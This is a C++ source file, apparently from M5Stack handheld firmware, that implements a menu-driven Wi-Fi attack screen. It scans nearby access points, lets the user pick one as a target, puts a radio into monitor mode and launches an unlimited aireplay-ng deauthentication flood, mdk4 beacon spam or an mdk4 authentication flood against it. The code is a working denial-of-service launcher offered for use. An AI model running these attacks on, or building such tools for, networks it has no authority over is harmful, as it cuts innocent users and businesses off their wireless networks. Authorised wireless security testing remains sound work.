/*
 * SPDX-FileCopyrightText: 2026 M5Stack Technology CO LTD
 *
 * SPDX-License-Identifier: MIT
 */

#include "wifi_attack_screen.h"

#include "asset_manager.h"
#include "bindings.h"
#include "capabilities.h"
#include "focus_list.h"
#include "network.h"
#include "theme.h"
#include "ui_const.h"
#include "wifi_monitor.h"

#include <algorithm>
#include <cstdio>
#include <sstream>

namespace screen {
namespace {

constexpr std::size_t kMaxLog = 48 * 1024;

} // namespace

WifiAttackScreen::WifiAttackScreen(ModuleContext& context) : ModuleScreen(context) {}

WifiAttackScreen::~WifiAttackScreen() {
    stop_module();
}

void WifiAttackScreen::start_module() {
    if (!platform::binary_exists("iw") || !platform::binary_exists("airmon-ng")) {
        set_state(State::Unavailable, "`iw`/`airmon-ng` not installed (packages: iw, aircrack-ng).");
        return;
    }
    interface_ = platform::pick_monitor_interface();
    if (interface_.empty()) {
        set_state(State::Unavailable,
                  "No dedicated Wi-Fi radio for monitor mode (wlan0 is the uplink and is never switched).");
        return;
    }
    stopped_ = false;
    aps_.clear();
    scan_output_.clear();
    log_output_.clear();
    set_state(State::Running, "");
    phase_ = Phase::Scan;
    if (status_label_) {
        lv_label_set_text(status_label_, ("Scanning " + interface_ + " ...").c_str());
    }
    const std::string script =
        "export PATH=\"$PATH:/usr/local/sbin:/usr/sbin:/sbin\"; ip link set " + interface_ +
        " up 2>/dev/null || true; timeout 30 iw dev " + interface_ + " scan 2>&1";
    if (!runner_.start({"/bin/sh", "-c", script}, &WifiAttackScreen::on_output_trampoline, this, {}, true)) {
        set_state(State::Failed, "Could not start scan.");
    }
}

void WifiAttackScreen::stop_module() {
    if (stopped_) {
        return;
    }
    stopped_ = true;
    runner_.stop();
    platform::cleanup_monitor(interface_, monitor_iface_);
    monitor_iface_.clear();
    phase_ = Phase::Idle;
}

void WifiAttackScreen::build_module(lv_obj_t* module_area) {
    const lv_font_t* font = assets().load_standard_font(10, app::StandardFontWeight::Regular);
    const lv_font_t* face = font ? font : &lv_font_montserrat_10;

    status_label_ = lv_label_create(module_area);
    lv_obj_set_pos(status_label_, 4, 1);
    lv_obj_set_width(status_label_, 312);
    lv_obj_set_height(status_label_, 14);
    lv_label_set_long_mode(status_label_, LV_LABEL_LONG_DOT);
    lv_obj_set_style_text_font(status_label_, face, 0);
    reactive::bind_theme(status_label_, view_model().dark_mode_subject(), reactive::ThemeRole::Text);

    list_ = std::make_unique<view::widgets::FocusList>(module_area, view_model(), assets(), group());
    list_->build();
    lv_obj_set_height(list_->root(), 92);
    lv_obj_align(list_->root(), LV_ALIGN_TOP_MID, 0, 16);
    list_->set_on_activate([this](int32_t index) {
        if (phase_ == Phase::ApList) {
            if (index >= 0 && static_cast<std::size_t>(index) < aps_.size()) {
                show_actions(static_cast<std::size_t>(index));
            }
        }
        else if (phase_ == Phase::ActionList) {
            if (index == 0) {
                start_attack(AttackPlan::Deauth);
            }
            else if (index == 1) {
                start_attack(AttackPlan::Beacon);
            }
            else if (index == 2) {
                start_attack(AttackPlan::AuthFlood);
            }
            else {
                show_ap_list();
            }
        }
    });

    log_box_ = lv_obj_create(module_area);
    lv_obj_remove_style_all(log_box_);
    lv_obj_set_pos(log_box_, 2, 16);
    lv_obj_set_size(log_box_, 316, 92);
    lv_obj_set_style_pad_all(log_box_, 2, 0);
    lv_obj_set_scroll_dir(log_box_, LV_DIR_VER);
    lv_obj_set_scrollbar_mode(log_box_, LV_SCROLLBAR_MODE_AUTO);

    log_label_ = lv_label_create(log_box_);
    lv_label_set_long_mode(log_label_, LV_LABEL_LONG_WRAP);
    lv_obj_set_width(log_label_, LV_PCT(100));
    lv_obj_set_style_text_font(log_label_, face, 0);
    reactive::bind_theme(log_label_, view_model().dark_mode_subject(), reactive::ThemeRole::Text);
    lv_obj_add_flag(log_box_, LV_OBJ_FLAG_HIDDEN);
}

bool WifiAttackScreen::handle_back() {
    if (phase_ == Phase::ActionList) {
        show_ap_list();
        return true;
    }
    if (phase_ == Phase::Setup || phase_ == Phase::Attack) {
        stop_attack(true);
        return true;
    }
    return false;
}

void WifiAttackScreen::on_output_trampoline(void* owner, const std::string& text, bool exited) {
    static_cast<WifiAttackScreen*>(owner)->on_output(text, exited);
}

void WifiAttackScreen::on_output(const std::string& text, bool exited) {
    if (stopped_) {
        return;
    }
    if (phase_ == Phase::Scan) {
        if (scan_output_.size() < 512 * 1024) {
            scan_output_ += text;
        }
        if (exited) {
            populate_aps();
        }
        return;
    }
    if (phase_ == Phase::Setup) {
        if (!exited) {
            return;
        }
        monitor_iface_ = platform::find_monitor_interface(interface_);
        if (monitor_iface_.empty() || !platform::is_valid_interface_name(monitor_iface_)) {
            platform::cleanup_monitor(interface_, monitor_iface_);
            set_state(State::Failed, "Could not create monitor interface on " + interface_ + ".");
            return;
        }
        const model::ApInfo& ap = aps_[selected_ap_];
        if (ap.channel > 0 && !platform::set_interface_channel(monitor_iface_, ap.channel)) {
            append_log("warning: could not tune " + monitor_iface_ + " to channel " + std::to_string(ap.channel) + "\n");
        }
        std::vector<std::string> argv;
        if (plan_ == AttackPlan::Deauth) {
            append_log("aireplay-ng --deauth 0 -a " + ap.bssid + " " + monitor_iface_ + "\n");
            argv = {"aireplay-ng", "--deauth", "0", "-a", ap.bssid, monitor_iface_};
        }
        else if (plan_ == AttackPlan::Beacon) {
            const std::string ssid = ap.ssid.empty() ? "FreeWiFi" : ap.ssid;
            append_log("mdk4 " + monitor_iface_ + " b -s 100 -n " + ssid + "\n");
            argv = {"mdk4", monitor_iface_, "b", "-s", "100", "-n", ssid};
        }
        else {
            append_log("mdk4 " + monitor_iface_ + " a -a " + ap.bssid + "\n");
            argv = {"mdk4", monitor_iface_, "a", "-a", ap.bssid};
        }
        phase_ = Phase::Attack;
        if (status_label_) {
            const std::string status = "ACTIVE on " + ap.bssid + " (ESC stop)";
            lv_label_set_text(status_label_, status.c_str());
        }
        if (!runner_.start(argv, &WifiAttackScreen::on_output_trampoline, this, {}, true)) {
            append_log("Could not start attack command.\n");
            stop_attack(true);
        }
        return;
    }
    if (phase_ == Phase::Attack) {
        append_log(text);
    }
}

void WifiAttackScreen::populate_aps() {
    aps_ = model::parse_iw_scan(scan_output_);
    std::sort(aps_.begin(), aps_.end(), [](const model::ApInfo& a, const model::ApInfo& b) {
        return a.signal_dbm > b.signal_dbm;
    });
    if (aps_.empty()) {
        if (status_label_) {
            lv_label_set_text(status_label_, "No access points found");
        }
        phase_ = Phase::ApList;
        return;
    }
    show_ap_list();
}

void WifiAttackScreen::show_ap_list() {
    if (list_) {
        lv_obj_remove_flag(list_->root(), LV_OBJ_FLAG_HIDDEN);
    }
    if (log_box_) {
        lv_obj_add_flag(log_box_, LV_OBJ_FLAG_HIDDEN);
    }
    if (!list_) {
        return;
    }
    list_->clear();
    for (const auto& ap : aps_) {
        std::ostringstream value;
        value << "ch" << ap.channel << " " << ap.signal_dbm << "dBm " << ap.security;
        list_->add_row(ap.ssid.empty() ? "(hidden " + ap.bssid + ")" : ap.ssid,
                       value.str(),
                       true,
                       view::ICON_WIFI_HIGH);
    }
    if (aps_.empty()) {
        list_->add_row("(no APs)", "");
    }
    phase_ = Phase::ApList;
    list_->focus_selected();
    if (status_label_) {
        const std::string status =
            std::to_string(aps_.size()) + " APs on " + interface_ + " — pick target";
        lv_label_set_text(status_label_, status.c_str());
    }
}

void WifiAttackScreen::show_actions(std::size_t ap_index) {
    if (ap_index >= aps_.size() || !list_) {
        return;
    }
    selected_ap_ = ap_index;
    list_->clear();
    list_->add_row("Deauth flood", "aireplay-ng", true, view::ICON_LIGHTNING);
    list_->add_row("Beacon spam", "mdk4", true, view::ICON_BROADCAST);
    list_->add_row("Auth flood", "mdk4", true, view::ICON_PACKET);
    list_->add_row("< Back", "", true, view::ICON_SQUARE_ARROW_LEFT);
    phase_ = Phase::ActionList;
    list_->focus_selected();
    const auto& ap = aps_[ap_index];
    if (status_label_) {
        const std::string status =
            (ap.ssid.empty() ? ap.bssid : ap.ssid) + " / ch" + std::to_string(ap.channel);
        lv_label_set_text(status_label_, status.c_str());
    }
}

void WifiAttackScreen::start_attack(AttackPlan plan) {
    const auto& ap = aps_[selected_ap_];
    if (plan == AttackPlan::Deauth) {
        if (!platform::binary_exists("aireplay-ng")) {
            if (status_label_) {
                lv_label_set_text(status_label_, "aireplay-ng missing (aircrack-ng)");
            }
            return;
        }
    }
    else if (!platform::binary_exists("mdk4")) {
        if (status_label_) {
            lv_label_set_text(status_label_, "mdk4 missing — System > Install tools");
        }
        return;
    }
    (void)ap;
    plan_ = plan;
    output_.clear();
    log_output_.clear();
    if (list_) {
        lv_obj_add_flag(list_->root(), LV_OBJ_FLAG_HIDDEN);
    }
    if (log_box_) {
        lv_obj_remove_flag(log_box_, LV_OBJ_FLAG_HIDDEN);
    }
    if (log_label_) {
        lv_label_set_text(log_label_, "");
    }
    if (status_label_) {
        lv_label_set_text(status_label_, "Starting monitor mode...");
    }
    phase_ = Phase::Setup;
    const std::string script = platform::monitor_start_script(interface_);
    if (!runner_.start({"/bin/sh", "-c", script}, &WifiAttackScreen::on_output_trampoline, this, {}, true)) {
        stop_attack(true);
    }
}

void WifiAttackScreen::stop_attack(bool resume_actions) {
    runner_.stop();
    platform::cleanup_monitor(interface_, monitor_iface_);
    monitor_iface_.clear();
    if (resume_actions) {
        if (log_box_) {
            lv_obj_add_flag(log_box_, LV_OBJ_FLAG_HIDDEN);
        }
        if (list_) {
            lv_obj_remove_flag(list_->root(), LV_OBJ_FLAG_HIDDEN);
        }
        show_actions(selected_ap_);
        if (status_label_) {
            lv_label_set_text(status_label_, "Stopped — pick action");
        }
    }
}

void WifiAttackScreen::append_log(const std::string& text) {
    if (!log_label_ || !log_box_ || text.empty()) {
        return;
    }
    if (log_output_.size() < kMaxLog) {
        log_output_ += text;
    }
    if (log_output_.size() >= kMaxLog) {
        log_output_.erase(0, log_output_.size() - kMaxLog + kMaxLog / 4);
        lv_label_set_text(log_label_, log_output_.c_str());
    }
    else {
        lv_label_ins_text(log_label_, LV_LABEL_POS_LAST, text.c_str());
    }
    lv_obj_update_layout(log_box_);
    lv_obj_scroll_to_y(log_box_, lv_obj_get_scroll_y(log_box_) + lv_obj_get_scroll_bottom(log_box_), LV_ANIM_OFF);
}

std::unique_ptr<ModuleScreen> create_wifi_attack_screen(ModuleContext& context) {
    return std::make_unique<WifiAttackScreen>(context);
}

} // namespace screen
